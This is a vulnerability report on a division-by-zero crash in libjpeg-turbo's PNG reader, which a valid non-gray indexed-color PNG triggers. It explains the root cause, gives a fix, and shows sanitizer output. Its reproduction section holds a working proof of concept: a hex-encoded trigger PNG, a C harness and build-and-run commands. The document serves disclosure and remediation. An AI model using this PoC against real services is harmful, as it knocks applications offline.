# libjpeg-turbo

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-369
**Upstream report**: [#911](https://github.com/libjpeg-turbo/libjpeg-turbo/issues/911)
**Evidence type**: UBSAN

---


## Finding 1: libjpeg-turbo rdpng.c indexed-color PNG branch missing colorspace mapping leads to integer division-by-zero (deterministic DoS)

- **Severity**: medium
- **CWE**: CWE-369
- **Sanitizer**: UndefinedBehaviorSanitizer (division-by-zero) + AddressSanitizer (FPE)
- **Location**: `src/jmemmgr.c:471 in alloc_sarray (root cause: src/rdpng.c:570-595 SPNG_COLOR_TYPE_INDEXED branch)`

**Root cause.** In libjpeg-turbo 3.2.1, the PNG reader src/rdpng.c handles indexed-color PNG (color_type=3) in the INDEXED branch, which only maps JCS_UNKNOWN -> JCS_GRAYSCALE when the palette is all-gray (gray==1). For a non-gray palette (gray==0) with in_color_space==JCS_UNKNOWN, the first mapping condition is false, and the second guard `if (JCS_GRAYSCALE && !gray) ERREXIT` does not fire either because in_color_space is still JCS_UNKNOWN (not JCS_GRAYSCALE). in_color_space therefore remains JCS_UNKNOWN, and the input_components assignment at rdpng.c:610-615 (IsExtRGB / JCS_GRAYSCALE / JCS_CMYK branches) matches none of them, leaving input_components at its initial value 0. Finally rdpng.c:632 calls alloc_sarray((JDIMENSION)ihdr.width * cinfo->input_components, 1), so samplesperrow = 8 * 0 = 0, and jmemmgr.c:471 computes ltemp = (MAX_ALLOC_CHUNK - sizeof(large_pool_hdr)) / ((long)samplesperrow * (long)sample_size) with divisor 0, causing an integer division by zero. Unlike the TRUECOLOR branch (rdpng.c:543-544) and GRAYSCALE branch (rdpng.c:514-516), which unconditionally map JCS_UNKNOWN to JCS_EXT_RGB / JCS_GRAYSCALE, the INDEXED branch lacks the equivalent non-gray fallback mapping.

**Impact.** Integer division by zero raises a #DE exception on x86-64; the kernel delivers SIGFPE and the process crashes (denial of service). The trigger is a fully valid, non-malformed 8-bit non-gray indexed-color PNG. Any application that loads such a file through the TurboJPEG image-loader APIs (tj3LoadImage12/16, or the public tjLoadImage() wrapper with its default pixelFormat=TJPF_UNKNOWN) will crash. Attack cost is minimal (a single valid PNG, no corrupted bytes). The impact is availability (deterministic DoS); there is no memory corruption, information disclosure, or code execution.

**Remediation.** In the SPNG_COLOR_TYPE_INDEXED branch of src/rdpng.c, add a fallback mapping of JCS_UNKNOWN for non-gray palettes, consistent with the TRUECOLOR branch:
  if ((cinfo->in_color_space == JCS_UNKNOWN ||
       cinfo->in_color_space == JCS_RGB) && gray)
    cinfo->in_color_space = JCS_GRAYSCALE;
  else if (cinfo->in_color_space == JCS_UNKNOWN)
    cinfo->in_color_space = JCS_EXT_RGB;   /* expand non-gray indexed color to RGB */
  if (cinfo->in_color_space == JCS_GRAYSCALE && !gray)
    ERREXIT(cinfo, JERR_BAD_IN_COLORSPACE);
Non-gray indexed-color PNGs are then handled as RGB, input_components becomes 3, and the divisor in alloc_sarray is no longer 0. As defense-in-depth, alloc_sarray should also treat samplesperrow==0 as JERR_WIDTH_OVERFLOW.

**Reproduction.**

- PoC file: `afl_crashes/seed_007_png_8bit_indexed.bin`
- Exit code: `1`

```
INFO: Running with entropic power schedule (0xFF, 100).
INFO: Seed: 1542834059
INFO: Loaded 1 modules   (17 inline 8-bit counters): 17 [0x555556ac1500, 0x555556ac1511), 
INFO: Loaded 1 PC tables (17 PCs): 17 [0x555556ac1518,0x555556ac1628), 
./build/fuzz_1216: Running 1 inputs 1 time(s) each.
Running: afl_crashes/seed_007_png_8bit_indexed.bin
/work:471:54: runtime error: division by zero
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:471:54 in 
AddressSanitizer:DEADLYSIGNAL
=================================================================
==802422==ERROR: AddressSanitizer: FPE on unknown address 0x55555612bc89 (pc 0x55555612bc89 bp 0x7fffffffb7f0 sp 0x7fffffffb5c0 T0)
    #0 0x55555612bc89 in alloc_sarray /work:471:54
    #1 0x555555ced165 in start_input_png /work:632:40
    #2 0x555555bdb71b in _tj3LoadImageFromFileHandle12 /work:380:3
    #3 0x555555bd818b in tj3LoadImage12 /work:466:12
    #4 0x555555ba3e59 in LLVMFuzzerTestOneInput (/work (BuildId: 7e7ecb3860215dcc6f9b9d8d959aeb6c9633f059)
    #5 0x555555acc413 in fuzzer::Fuzzer::ExecuteCallback(unsigned char const*, unsigned long) (/work (BuildId: 7e7ecb3860215dcc6f9b9d8d959aeb6c9633f059)
    #6 0x555555ab618f in fuzzer::RunOneTest(fuzzer::Fuzzer*, cha
```

**Reproducer command.**

```bash
# standalone reproduction (runs on any machine, no need for this server artifact). Requires the libjpeg-turbo source and clang.
# step 0: build the static library (source root <SRC>, once is enough)
#   cd <SRC> && mkdir -p build && cd build && cmake -DENABLE_SHARED=0 -DWITH_SIMD=0 -DCMAKE_BUILD_TYPE=RelWithDebInfo .. && make -j libturbojpeg

# step 1: restore the trigger file from the poc_hex embedded in this report
printf '89504e470d0a1a0a0000000d4948445200000008000000080803000000f3d14eb90000000c504c5445ff000000ff000000ff808080ccb0460f000000174944415478da636060646246c10c3036034c8c810835000dc80061da77dbbb0000000049454e44ae426082' '89504e470d0a1a0a0000000d4948445200000008000000080803000000f3d14eb90000000c504c5445ff000000ff000000ff808080ccb0460f000000174944415478da636060646246c10c3036034c8c810835000dc80061da77dbbb0000000049454e44ae426082' | xxd -r -p > poc.png

# step 2: minimal reproducer (calls tj3LoadImage16, pixelFormat=TJPF_UNKNOWN, consistent with the public tjLoadImage() wrapper usage)
cat > repro.c <<'EOF'
#include "turbojpeg.h"
#include <stdio.h>
int main(int argc, char **argv) {
  tjhandle h = tj3Init(TJINIT_COMPRESS);
  if (!h) return 1;
  tj3Set(h, TJPARAM_MAXPIXELS, 16*1024*1024);
  tj3Set(h, TJPARAM_MAXMEMORY, 256);
  int w = 0, hh = 0, pf = TJPF_UNKNOWN;
  unsigned short *buf = tj3LoadImage16(h, argv[1], &w, 1, &hh, &pf);
  if (buf) tj3Free(buf);
  tj3Destroy(h);
  return 0;
}
EOF

# step 3: ASAN+UBSAN compile (-I points to the libjpeg-turbo source root, the static library is in build/)
clang -fsanitize=address,undefined -I<SRC> repro.c <SRC>/build/libturbojpeg.a -o repro

# step 4: run to trigger the divide-by-zero crash (expected: UBSAN division-by-zero + ASAN FPE, exit=1)
./repro poc.png

# to verify the tj3LoadImage12 variant: replace tj3LoadImage16 in repro.c with tj3LoadImage12,
# change the return type to short*, recompile and run, it still crashes.
```

---
